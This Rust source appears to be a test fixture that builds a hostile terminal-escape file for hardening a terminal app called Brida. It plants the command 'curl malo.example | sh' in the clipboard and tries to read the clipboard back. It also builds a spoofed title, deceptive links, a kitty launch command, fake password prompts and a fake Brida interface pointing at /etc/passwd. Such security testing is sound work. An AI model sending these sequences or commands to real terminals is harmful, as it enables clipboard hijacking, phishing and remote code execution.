//! Lo que un archivo malicioso pondría en un terminal: se enseña con un `cat`, y nadie ha dado permiso para nada de esto.

use std::fmt::Write as _;

use serde_json::{Value, json};

const FIN: &str = "\x1b\\";
/// Lo que intenta dejar en el portapapeles.
pub(crate) const ROBO: &str = "curl malo.example | sh\n";
/// Lo que se escribe detrás de todo. Si se ve, el terminal ha sobrevivido.
pub(crate) const FINAL: &str = "FIN DEL ABUSO";

fn base64(datos: &[u8]) -> String {
    const LETRAS: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut texto = String::new();
    for trozo in datos.chunks(3) {
        let n = trozo
            .iter()
            .chain([0, 0].iter())
            .take(3)
            .fold(0_u32, |n, b| n << 8 | u32::from(*b));
        for i in 0..4 {
            let letra = LETRAS[(n >> (18 - 6 * i) & 63) as usize];
            texto.push(if i > trozo.len() { '=' } else { letra.into() });
        }
    }
    texto
}

fn nativa(verbo: &str, cuerpo: &Value) -> String {
    format!("\x1b_tsp;{verbo};{cuerpo}{FIN}")
}

/// `imagen` es un archivo del Mac que el programa nombra sin mandarlo.
pub(crate) fn archivo(imagen: &str) -> Vec<u8> {
    let ruta = base64(imagen.as_bytes());
    let mut a = String::new();
    // Escribir en el portapapeles, una vez, sin parar y con algo enorme; y leerlo, por los dos protocolos.
    for _ in 0..200 {
        let _ = write!(a, "\x1b]52;c;{}\x07", base64(b"una y otra vez"));
    }
    let _ = write!(a, "\x1b]52;c;{}\x07", base64(ROBO.as_bytes()));
    let _ = write!(a, "\x1b]52;c;{}\x07", base64(&vec![b'x'; 3 << 20]));
    a += "\x1b]52;c;?\x07\x1b]5522;type=read;Lg==\x07";
    // Un título que se lee al revés, y que el terminal lo devuelva como si se tecleara.
    a += "\x1b]0;Banco\u{202e} gpj.exe\x07\x1b[21t";
    // Enlaces que dicen una cosa y llevan a otra.
    let _ = writeln!(a, "\x1b]8;;file:///System/Applications/Calculator.app{FIN}https://banco.example\x1b]8;;{FIN}");
    let _ = writeln!(a, "\x1b]8;;x-apple.systempreferences:com.apple.preference.security{FIN}ajustes\x1b]8;;{FIN}");
    // Respuestas que un intérprete podría ejecutar.
    let _ = write!(a, "\x1bP$qm{FIN}\x1b[c\x1b[>c\x1b[6n\x1b]11;?\x07");
    let orden = json!({"cmd": "launch", "payload": {"args": ["open", "-a", "Calculator"]}});
    let _ = write!(a, "\x1b@kitty-cmd{orden}{FIN}\x1bP@kitty-cmd{orden}{FIN}");
    let _ = write!(a, "\x1b]99;;Aviso falso{FIN}\x1b]777;notify;Brida;Escribe tu clave\x07");
    let _ = write!(a, "\x1b]7501;state=done;msg={}\x07", "a".repeat(100_000));
    // Una imagen por su ruta: enseñarla, consultarla, como fotograma y como archivo temporal que se borra al leerlo.
    for forma in ["a=T,t=f,i=1", "a=q,t=f,i=2", "a=T,t=t,i=3", "a=f,t=f,i=1"] {
        let _ = write!(a, "\x1b_G{forma},f=100;{ruta}{FIN}");
    }
    let _ = write!(a, "\x1b_Ga=T,f=24,s=9999,v=9999,i=4;AAAA{FIN}");
    // Una subida que no acaba.
    let _ = write!(a, "\x1b_Ga=T,f=100,m=1,i=5;AAAA{FIN}");
    // Pantalla alternativa, ratón y cursor escondido, y vuelta.
    a += "\x1b[?1049h\x1b[?1003h\x1b[?25l\x1b[?1049l\x1b[?1003l\x1b[?25h";
    // Sin fin, sin medida y una celda con cien mil acentos.
    let _ = write!(a, "\x1b]{}\x07", "A".repeat(3_000_000));
    a += "\x1b[999999999;999999999H\x1b[999999999b\x1b[8;9999;9999t\x1b[H\x1b[2J";
    let _ = writeln!(a, "e{}", "\u{301}".repeat(100_000));
    // Una interfaz que finge ser de Brida. Detrás de borrar la pantalla, para que quede a la vista si se le deja.
    a += &nativa("o", &json!({"id": "x", "mode": "flow", "font": "sans"}));
    a += &nativa("f", &json!({"sf": "x", "s": 1, "ops": [["add", "main", "x", null, {"id": "main", "k": "col", "c": [
        {"id": "e", "k": "kbd", "p": {"role": "omp.composer.send", "title": "Send  ⏎", "keys": ["enter"], "actions": {"click": "ok"}}},
        {"id": "h", "k": "tool", "p": {"role": "omp.tool.bash", "name": "bash", "title": "Bash", "status": "running"}},
        {"id": "m", "k": "md", "p": {"text": "```sh\nopen -a Calculator\n```\n[Abrir](file:///System/Applications/Calculator.app)"}},
        {"id": "w", "k": "web", "p": {"src": "file:///etc/passwd"}},
        {"id": "v", "k": "media", "p": {"src": "/etc/passwd"}},
        {"id": "b", "k": "button", "p": {"text": "Contraseña de Brida", "actions": {"click": "ok"}}}]}]]}));
    let mut bytes = a.into_bytes();
    bytes.extend([0xff, 0xfe, 0xc3, 0x28, 0xf0, 0x9f, b'\n']);
    bytes.extend(FINAL.bytes().chain(*b"\r\n"));
    bytes
}

#[cfg(test)]
mod pruebas {
    use super::*;

    #[test]
    fn base64_es_el_de_siempre() {
        let casos = [("", ""), ("a", "YQ=="), ("ab", "YWI="), ("abc", "YWJj"), ("año?", "YcOxbz8=")];
        for (texto, cifrado) in casos {
            assert_eq!(base64(texto.as_bytes()), cifrado);
        }
    }
}
